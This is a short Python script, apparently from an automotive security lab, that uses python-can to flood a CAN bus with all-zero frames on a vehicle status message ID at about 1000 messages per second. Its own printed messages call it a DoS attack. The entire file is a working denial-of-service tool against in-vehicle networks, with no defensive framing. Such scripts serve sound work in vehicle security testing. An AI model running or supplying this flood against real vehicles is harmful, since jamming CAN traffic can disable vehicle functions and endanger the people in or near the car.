import can
import time

from config import CHANNEL, INTERFACE, VEHICLE_STATUS_ID

bus = can.interface.Bus(channel=CHANNEL, interface=INTERFACE)

print("DoS flood started on ID 0x100...")

try:
    while True:

        msg = can.Message(
            arbitration_id=VEHICLE_STATUS_ID,
            data=[0, 0, 0, 0, 0, 0, 0, 0],
            is_extended_id=False
        )

        bus.send(msg)
        time.sleep(0.001)          # ~1000 msg/s for a more aggressive flood
except KeyboardInterrupt:
    print("\nDoS attack stopped.")
finally:
    bus.shutdown()